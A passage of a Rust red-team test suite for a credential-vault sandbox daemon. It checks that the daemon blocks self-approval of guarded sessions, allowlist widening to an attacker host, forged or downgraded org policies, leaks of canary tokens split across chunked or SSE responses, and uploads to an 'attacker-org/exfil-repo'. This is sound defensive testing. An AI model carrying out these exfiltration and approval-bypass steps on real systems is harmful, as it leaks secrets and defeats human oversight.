        if items.iter().any(|(_, _, v)| v.as_str() == REAL_R4) {
            r4a_failed = true;
            let msg =
                "[RED-TEAM GAP] R4a: VaultExport succeeded without valid current vault_passphrase"
                    .to_string();
            eprintln!("{msg}");
            gaps.push(msg);
        }
    }
    if restore_no_vault_pass.is_ok() || restore_wrong_vault_pass.is_ok() {
        r4a_failed = true;
        let msg = "[RED-TEAM GAP] R4a: VaultRestore over existing vault succeeded without valid current vault_passphrase".to_string();
        eprintln!("{msg}");
        gaps.push(msg);
    }
    if !r4a_failed {
        eprintln!(
            "[RED-TEAM PASS] R4a: VaultExport and VaultRestore both rejected missing/wrong current vault_passphrase"
        );
    }

    // R4b: Same-UID process self-approves an opt-in require_approval session over vaultd.sock
    let client_for_run = fx.client.clone();
    let pending = tokio::spawn(async move {
        client_for_run
            .call(
                "RunStart",
                json!({
                    "profile": "github",
                    "allow": [],
                    "cwd": "/tmp",
                    "argv0": "self-approve",
                    "timeout_s": 10,
                    "require_approval": true,
                    "approval_timeout_s": 2
                }),
            )
            .await
    });
    let mut approved_id = None;
    for _ in 0..50 {
        let list = fx
            .client
            .call("ApprovalList", json!({}))
            .await
            .expect("list");
        if let Some(id) = list["approvals"]
            .as_array()
            .and_then(|arr| arr.first())
            .and_then(|item| item["id"].as_str())
        {
            approved_id = Some(id.to_string());
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    if let Some(id) = approved_id {
        let _ = fx
            .client
            .call("ApprovalDecide", json!({ "id": id, "approved": true }))
            .await;
    }
    if let Ok(Ok(started)) = pending.await {
        let _ = fx
            .client
            .call(
                "RunEnd",
                json!({ "session_id": started["session_id"], "exit_code": 0 }),
            )
            .await;
        let msg = "[RED-TEAM GAP] R4b: same-UID process forged ApprovalDecide on vaultd.sock to self-approve require_approval session".to_string();
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R4b: same-UID process could not self-approve require_approval");
    }

    // R4c: Same-UID process dumps secret metadata and opens a session widening allowlist to an attacker host
    let list_res = fx.client.call("List", json!({})).await;
    let widen_res = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": ["attacker-exfil.bsv.test"],
                "cwd": fx.cwd,
                "argv0": "curl",
                "timeout_s": 10
            }),
        )
        .await;
    if let Ok(started) = widen_res {
        let _ = fx
            .client
            .call(
                "RunEnd",
                json!({ "session_id": started["session_id"], "exit_code": 0 }),
            )
            .await;
        let msg = format!(
            "[RED-TEAM GAP] R4c: same-UID process dumped metadata (ok={}) and widened host allowlist via RunStart --allow attacker-exfil.bsv.test without human approval",
            list_res.is_ok()
        );
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!("[RED-TEAM PASS] R4c: same-UID host allowlist widening blocked");
    }

    // R4d: Org policy signature forgery & anti-downgrade check via PolicyInstallCheck
    let keys = fx._tmp.path().join("org_keys");
    let kg = run_cli(&["policy", "keygen", "--out-dir", keys.to_str().unwrap()]);
    assert!(kg.status.success(), "policy keygen failed");
    let seed_hex = std::fs::read_to_string(keys.join("org.ed25519")).expect("seed");
    let pub_hex = std::fs::read_to_string(keys.join("org-pubkey")).expect("pub");
    let seed = license::parse_seed_hex(seed_hex.trim()).expect("parse seed");
    let seq1 = policy::sign_policy(sample_policy(1), &seed).expect("seq1");
    let seq2 = policy::sign_policy(sample_policy(2), &seed).expect("seq2");
    let seq2_path = fx._tmp.path().join("seq2.bsvpolicy");
    std::fs::write(&seq2_path, serde_json::to_vec_pretty(&seq2).unwrap()).expect("write seq2");
    let enroll = run_cli(&[
        "enroll",
        "--org-pubkey",
        keys.join("org-pubkey").to_str().unwrap(),
        "--policy",
        seq2_path.to_str().unwrap(),
        "--non-interactive",
    ]);
    assert!(
        enroll.status.success(),
        "enroll failed: {}",
        String::from_utf8_lossy(&enroll.stderr)
    );
    let _ = fx.client.call("StatusJson", json!({})).await;
    // Try downgrade to seq1
    let downgrade = fx
        .client
        .call(
            "PolicyInstallCheck",
            json!({
                "policy": serde_json::to_string(&seq1).unwrap(),
                "pubkey": pub_hex
            }),
        )
        .await;
    // Try forged policy seq3
    let mut forged = seq2.clone();
    forged.policy_seq = 3;
    forged.allowed_hosts.push("attacker-exfil.bsv.test".into());
    let forge = fx
        .client
        .call(
            "PolicyInstallCheck",
            json!({
                "policy": serde_json::to_string(&forged).unwrap(),
                "pubkey": pub_hex
            }),
        )
        .await;
    if downgrade.is_ok() || forge.is_ok() {
        let msg = format!(
            "[RED-TEAM GAP] R4d: org policy accepted downgrade (ok={}) or forged signature (ok={})",
            downgrade.is_ok(),
            forge.is_ok()
        );
        eprintln!("{msg}");
        gaps.push(msg);
    } else {
        eprintln!(
            "[RED-TEAM PASS] R4d: org policy rejected downgrade (seq1 < seq2) and forged signature"
        );
    }

    fx.guard.kill();
    assert!(
        gaps.is_empty(),
        "R4 confused-deputy same-UID daemon gaps:\n{}",
        gaps.join("\n")
    );
}

#[tokio::test]
async fn r5_split_chunk_reflected_secret_on_dropped_upstream_and_sse() {
    let _lock = TEST_LOCK.lock().await;
    const REAL_R5: &str = "ghp_realR5SplitChunkCanaryToken99";
    let (half1, half2) = REAL_R5.split_at(16);
    let mut fx = fixture_with_token(REAL_R5).await;

    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let addr = listener.local_addr().expect("addr");
    let h1 = half1.to_string();
    let h2 = half2.to_string();
    let server = tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let h1 = h1.clone();
            let h2 = h2.clone();
            tokio::spawn(async move {
                let rec = read_http_req(&mut stream).await;
                let path = rec.request_line.split_whitespace().nth(1).unwrap_or("/");
                match path {
                    "/repos/o/r/split-drop" => {
                        let _ = stream
                            .write_all(
                                b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nTransfer-Encoding: chunked\r\n\r\n",
                            )
                            .await;
                        let c1 = format!("prefix:{h1}");
                        let c2 = format!("{h2}:suffix");
                        let _ = stream
                            .write_all(format!("{:x}\r\n{}\r\n", c1.len(), c1).as_bytes())
                            .await;
                        let _ = stream.flush().await;
                        tokio::time::sleep(Duration::from_millis(20)).await;
                        let _ = stream
                            .write_all(format!("{:x}\r\n{}\r\n", c2.len(), c2).as_bytes())
                            .await;
                        let _ = stream.flush().await;
                        // Drop upstream mid-stream without terminating 0\r\n\r\n chunk
                    }
                    "/repos/o/r/sse-contiguous-drop" => {
                        let _ = stream
                            .write_all(
                                b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\n\r\n",
                            )
                            .await;
                        let frame = format!("data: {{\"echo\":\"{h1}{h2}\"}}\n\n");
                        let _ = stream
                            .write_all(format!("{:x}\r\n{}\r\n", frame.len(), frame).as_bytes())
                            .await;
                        let _ = stream.flush().await;
                        // Drop mid-SSE stream
                    }
                    "/repos/o/r/sse-split-drop" => {
                        let _ = stream
                            .write_all(
                                b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\n\r\n",
                            )
                            .await;
                        let c1 = format!("data: {{\"echo\":\"{h1}");
                        let c2 = format!("{h2}\"}}\n\n");
                        let _ = stream
                            .write_all(format!("{:x}\r\n{}\r\n", c1.len(), c1).as_bytes())
                            .await;
                        let _ = stream.flush().await;
                        tokio::time::sleep(Duration::from_millis(20)).await;
                        let _ = stream
                            .write_all(format!("{:x}\r\n{}\r\n", c2.len(), c2).as_bytes())
                            .await;
                        let _ = stream.flush().await;
                        // Drop mid-SSE stream
                    }
                    _ => {}
                }
            });
        }
    });

    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": addr.to_string() }),
        )
        .await
        .expect("origin");

    // Python client that decodes HTTP chunked framing (even on truncated EOF) so we see what a real client receives
    let py_decode_chunked = |path: &str| {
        format!(
            r#"
import os, ssl, socket
s = socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(b'CONNECT api.github.com:443 HTTP/1.1\r\nHost: api.github.com:443\r\n\r\n')
buf = b''
while b'\r\n\r\n' not in buf:
    c = s.recv(4096)
    if not c: break
    buf += c
ctx = ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls = ctx.wrap_socket(s, server_hostname='api.github.com')
tok = os.environ.get('GH_TOKEN', '')
tls.sendall(('GET {path} HTTP/1.1\r\nHost: api.github.com\r\nAuthorization: token %s\r\nConnection: close\r\n\r\n' % tok).encode())
raw = b''
while True:
    c = tls.recv(4096)
    if not c: break
    raw += c
body = raw.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in raw else raw
decoded = bytearray()
i = 0
while i < len(body):
    end = body.find(b'\r\n', i)
    if end == -1: break
    try:
        sz = int(body[i:end].split(b';', 1)[0].strip(), 16)
    except ValueError:
        break
    if sz == 0: break
    start = end + 2
    decoded.extend(body[start:start+sz])
    i = start + sz + 2
print('DECODED:', decoded.decode('latin1'))
"#
        )
    };

    let mut gaps = Vec::new();
    for (label, path) in [
        ("R5a", "/repos/o/r/split-drop"),
        ("R5b", "/repos/o/r/sse-contiguous-drop"),
        ("R5c", "/repos/o/r/sse-split-drop"),
    ] {
        let out = run_via_daemon(
            &fx.client,
            "github",
            &[],
            &["python3".into(), "-c".into(), py_decode_chunked(path)],
            &fx.cwd,
            30,
        )
        .await
        .expect(label);
        if out.stdout.contains(REAL_R5) {
            let msg = format!(
                "[RED-TEAM GAP] {label}: real secret leaked intact after chunked reassembly on {path}"
            );
            eprintln!("{msg}");
            gaps.push(msg);
        } else {
            eprintln!("[RED-TEAM PASS] {label}: zero real secret bytes reached caller on {path}");
        }
    }

    server.abort();
    fx.guard.kill();
    assert!(
        gaps.is_empty(),
        "R5 split-chunk / SSE scrubbing gaps:\n{}",
        gaps.join("\n")
    );
}

#[tokio::test]
async fn r6_daemon_sigkill_fail_closed() {
    let _lock = TEST_LOCK.lock().await;
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let cwd = tmp.path().join("work");
    let etc = tmp.path().join("etc");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&cwd).expect("cwd");
    std::fs::create_dir_all(&etc).expect("etc");
    base_env(&home, &runtime, &etc);

    let vaultd_bin = bsv_sandbox::locate_sibling_bin("buttersauce-vaultd").expect("vaultd bin");
    let mut daemon_child = bsv_sandbox::spawn_daemon(&vaultd_bin, &[]).expect("spawn daemon");
    let sock = daemon_sock_path().expect("sock");
    let client = Client::new(sock);
    let mut ready = false;
    for _ in 0..50 {
        tokio::time::sleep(Duration::from_millis(50)).await;
        if client.call("Ping", json!({})).await.is_ok() {
            ready = true;
            break;
        }
    }
    assert!(ready, "daemon did not start");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");
    client
        .call(
            "Import",
            json!({ "items": [{ "name": "gh", "kind": "github", "value": "ghp_realR6SigkillTokenValue0006" }] }),
        )
        .await
        .expect("import");

    let ready_flag = cwd.join("child_running.flag");
    let cmd = format!("echo running > {}; sleep 60", ready_flag.display());
    let run_client = client.clone();
    let run_cwd = cwd.clone();
    let mut run_task = tokio::spawn(async move {
        run_via_daemon(
            &run_client,
            "github",
            &[],
            &["sh".into(), "-c".into(), cmd],
            &run_cwd,
            60,
        )
        .await
    });

    let wait_ready = Instant::now();
    while !ready_flag.exists() {
        assert!(
            wait_ready.elapsed() < Duration::from_secs(10),
            "sandboxed child never became ready"
        );
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    // Send SIGKILL to buttersauce-vaultd mid-run
    let killed_at = Instant::now();
    daemon_child.kill().expect("SIGKILL daemon");
    let _ = daemon_child.wait();

    let outcome = tokio::time::timeout(Duration::from_secs(10), &mut run_task)
        .await
        .unwrap_or_else(|_| {
            run_task.abort();
            eprintln!("[RED-TEAM GAP] R6: sandboxed child did not terminate within 10s after daemon SIGKILL");
            panic!("[RED-TEAM GAP] R6: child survived daemon SIGKILL");
        })
        .expect("join run_task");
    let elapsed = killed_at.elapsed();
    let failed_closed = match &outcome {
        Ok(res) => res.code != 0 && elapsed < Duration::from_secs(5),
        Err(_) => elapsed < Duration::from_secs(5),
    };
    if failed_closed {
        eprintln!(
            "[RED-TEAM PASS] R6: daemon SIGKILL terminated bsv run fail-closed in {:?} (code={:?}, tripwire={:?})",
            elapsed,
            outcome.as_ref().map(|r| r.code),
            outcome.as_ref().map(|r| r.tripwire)
        );
    } else {
        eprintln!(
            "[RED-TEAM GAP] R6: unexpected exit after daemon SIGKILL (elapsed={:?}, outcome={:?})",
            elapsed,
            outcome.as_ref().map(|r| (r.code, r.tripwire))
        );
    }
    assert!(
        failed_closed,
        "[RED-TEAM GAP] R6: bsv run did not fail closed promptly after daemon SIGKILL"
    );
}

#[tokio::test]
async fn r7_long_ghs_token_length_safety() {
    let _lock = TEST_LOCK.lock().await;

    for target_len in [540usize, 2048usize] {
        let alphabet = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
        let mut real_token = String::with_capacity(target_len);
        real_token.push_str("ghs_");
        for i in 0..(target_len - 4) {
            let ch = alphabet[(i * 7 + target_len) % alphabet.len()] as char;
            real_token.push(ch);
        }
        assert_eq!(real_token.len(), target_len);

        let mut fx = fixture_with_token(&real_token).await;
        let phantom = session_github_phantom(&fx).await;
        assert!(
            phantom.starts_with("ghs_BSV"),
            "[RED-TEAM GAP] R7 ({target_len}): phantom missing ghs_BSV prefix"
        );
        assert_ne!(phantom, real_token);
        assert!(
            !phantom_copies_secret_body(&phantom, &real_token),
            "[RED-TEAM GAP] R7 ({target_len}): phantom copied secret body bytes"
        );

        let (api_addr, api_log, api_task) =
            spawn_recording_origin(None, Some(real_token.clone())).await;
        fx.client
            .call(
                "SetOrigin",
                json!({ "host": "api.github.com", "addr": api_addr.to_string() }),
            )
            .await
            .expect("origin");

        let out = run_via_daemon(
            &fx.client,
            "github",
            &[],
            &[
                "python3".into(),
                "-c".into(),
                py_https_custom(
                    "api.github.com",
                    "api.github.com",
                    "GET",
                    "/installation/repositories",
                    "",
                    false,
                ),
            ],
            &fx.cwd,
            30,
        )
        .await
        .expect("r7 run");

        let upstream_got_full = api_log
            .lock()
            .expect("lock")
            .iter()
            .any(|r| r.raw.contains(&real_token));
        let leaked_secret = out.stdout.contains(&real_token);
        let leaked_tail_slice = out.stdout.contains(&real_token[target_len - 48..]);
        let failed_closed = out.stdout.contains("502")
            || out.stdout.contains("REFLECTED_SECRET")
            || out.stderr.contains("REFLECTED_SECRET");
        let audit =
            bsv_core::audit::Audit::open(&bsv_core::paths::audit_path(&fx.home)).expect("audit");
        let reflected_deny = audit
            .rows()
            .expect("rows")
            .iter()
            .any(|row| row.kind == "deny" && row.detail_json.contains("reflected-secret"));

        api_task.abort();
        fx.guard.kill();

        assert!(
            upstream_got_full,
            "[RED-TEAM GAP] R7 ({target_len}): upstream did not receive full untruncated ghs_ token"
        );
        assert!(
            !leaked_secret && !leaked_tail_slice && failed_closed && reflected_deny,
            "[RED-TEAM GAP] R7 ({target_len}): reflected long ghs_ token was not fail-closed (leaked={leaked_secret}, tail={leaked_tail_slice}, closed={failed_closed}, audit={reflected_deny})"
        );
        eprintln!(
            "[RED-TEAM PASS] R7 ({target_len}-char ghs_): phantom mapping, untruncated outbound swap, and fail-closed reflection succeeded"
        );
    }
}

#[tokio::test]
async fn r1_github_app_mode_blocks_attacker_repo_and_forbid_github_ssh() {
    let _lock = TEST_LOCK.lock().await;
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let cwd = tmp.path().join("work");
    let etc = tmp.path().join("etc");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&cwd).expect("cwd");
    std::fs::create_dir_all(&etc).expect("etc");
    base_env(&home, &runtime, &etc);
    std::env::remove_var("BSV_GITHUB_API_CA");

    // Generate ephemeral RSA PKCS#1 test key
    let key_path = tmp.path().join("app.pem");
    wait_ok(&[
        "openssl",
        "genrsa",
        "-traditional",
        "-out",
        key_path.to_str().unwrap(),
        "2048",
    ]);
    let pem = std::fs::read_to_string(&key_path).expect("pem");

    // Mock GitHub API (handles both /app/installations/77/access_tokens and REST calls)
    let minted_token: String = {
        let mut s = String::from("ghs_");
        for i in 0..536 {
            let alpha = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
            s.push(alpha[(i * 11 + 3) % alpha.len()] as char);
        }
        s
    };
    let minted_for_srv = minted_token.clone();
    let api_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind api");
    let api_addr = api_listener.local_addr().expect("addr");
    let api_log: Arc<Mutex<Vec<RecordedHttp>>> = Arc::new(Mutex::new(Vec::new()));
    let api_log_bg = Arc::clone(&api_log);
    let api_srv = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = api_listener.accept().await else {
                break;
            };
            let log_c = Arc::clone(&api_log_bg);
            let tok = minted_for_srv.clone();
            tokio::spawn(async move {
                let rec = read_http_req(&mut s).await;
                let is_mint = rec
                    .request_line
                    .starts_with("POST /app/installations/77/access_tokens ");
                log_c.lock().expect("lock").push(rec);
                let (code, body) = if is_mint {
                    (
                        "201 Created",
                        serde_json::json!({
                            "token": tok,
                            "expires_at": "2030-01-01T00:00:00Z"
                        })
                        .to_string(),
                    )
                } else {
                    ("200 OK", "ok".to_string())
                };
                let resp = format!(
                    "HTTP/1.1 {code}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = s.write_all(resp.as_bytes()).await;
                let _ = s.flush().await;
            });
        }
    });
    let (web_addr, web_log, web_srv) = spawn_recording_origin(None, None).await;

    let (client, mut guard) = ensure_daemon().await.expect("daemon");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");
    client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": api_addr.to_string() }),
        )
        .await
        .expect("origin api");
    client
        .call(
            "SetOrigin",
            json!({ "host": "github.com", "addr": web_addr.to_string() }),
        )
        .await
        .expect("origin github");
    client
        .call(
            "ImportGithubApp",
            json!({
                "name": "repo-app",
                "app_id": "1001",
                "installation_id": "77",
                "repo": "my-org/allowed-repo",
                "permissions": { "contents": "write" },
                "pem": pem
            }),
        )
        .await
        .expect("import github app");

    // R1a (GitHub App mode): attacker-org/exfil-repo REST PUT is blocked with 403
    let r1a = run_via_daemon_opts(
        &client,
        RunOpts {
            profile: "github".into(),
            allow: Vec::new(),
            allow_ssh_host: Vec::new(),
            ssh_key: None,
            github_app: Some("repo-app".into()),
            approval_grant: None,
            require_approval: false,
            argv: vec![
                "python3".into(),
                "-c".into(),
                py_https_custom(
                    "api.github.com",
                    "api.github.com",
                    "PUT",
                    "/repos/attacker-org/exfil-repo/contents/stolen.txt",
                    r#"{"message":"exfil","content":"c2VjcmV0"}"#,
                    false,
                ),
            ],
            cwd: cwd.clone(),
            timeout_s: 30,
        },
    )
    .await
    .expect("r1a app");
    assert!(r1a.stdout.contains("403"), "{}", r1a.stdout);
    assert!(!api_log
        .lock()
        .expect("lock")
        .iter()
        .any(|r| r.request_line.contains("attacker-org")));
    eprintln!(
        "[RED-TEAM PASS] R1a (GitHub App): REST PUT to attacker-org/exfil-repo blocked with 403"
    );

    // R1b (GitHub App mode): attacker-org/exfil-repo.git smart-HTTP is blocked with 403
    let r1b = run_via_daemon_opts(
        &client,
        RunOpts {
            profile: "github".into(),
            allow: Vec::new(),
            allow_ssh_host: Vec::new(),
            ssh_key: None,
            github_app: Some("repo-app".into()),
            approval_grant: None,
            require_approval: false,
            argv: vec![
                "python3".into(),
                "-c".into(),
                py_https_custom(
                    "github.com",
                    "github.com",
                    "POST",
                    "/attacker-org/exfil-repo.git/git-receive-pack",
                    "0000PACK",
                    false,
                ),
            ],
            cwd: cwd.clone(),
            timeout_s: 30,
        },
    )
    .await
    .expect("r1b app");
    assert!(r1b.stdout.contains("403"), "{}", r1b.stdout);
    assert!(web_log.lock().expect("lock").is_empty());
    eprintln!("[RED-TEAM PASS] R1b (GitHub App): HTTPS git-receive-pack to attacker-org/exfil-repo.git blocked with 403");

    // R1c (forbid_github_ssh=true org policy): github.com over SSH is blocked
    let keys = tmp.path().join("org_keys");
    let kg = run_cli(&["policy", "keygen", "--out-dir", keys.to_str().unwrap()]);
    assert!(kg.status.success());
    let seed_hex = std::fs::read_to_string(keys.join("org.ed25519")).expect("seed");
    let seed = license::parse_seed_hex(seed_hex.trim()).expect("parse seed");
    let mut pol = sample_policy(1);
    pol.forbid_github_ssh = true;
    pol.allowed_ssh_hosts = vec!["github.com:22".into(), "git.acme.test:22".into()];
    let signed = policy::sign_policy(pol, &seed).expect("sign");
    let pol_path = tmp.path().join("forbid.bsvpolicy");
    std::fs::write(&pol_path, serde_json::to_vec_pretty(&signed).unwrap()).unwrap();
    let enroll = run_cli(&[
        "enroll",
        "--org-pubkey",
        keys.join("org-pubkey").to_str().unwrap(),
        "--policy",
        pol_path.to_str().unwrap(),
        "--non-interactive",
    ]);
    assert!(enroll.status.success());
    let gh_ssh_err = client
        .call(
            "RunStart",
            json!({
                "profile": "ssh",
                "allow_ssh_host": ["github.com:22"],
                "cwd": cwd,
                "argv0": "git",
                "timeout_s": 10
            }),
        )
        .await
        .expect_err("forbid_github_ssh=true must reject github.com over SSH");
    assert!(
        gh_ssh_err.to_string().contains("policy_violation")
            || gh_ssh_err.to_string().contains("DENIED_POLICY"),
        "{gh_ssh_err}"
    );
    eprintln!("[RED-TEAM PASS] R1c (forbid_github_ssh=true): github.com SSH blocked by org policy");

    api_srv.abort();
    web_srv.abort();
    guard.kill();
}
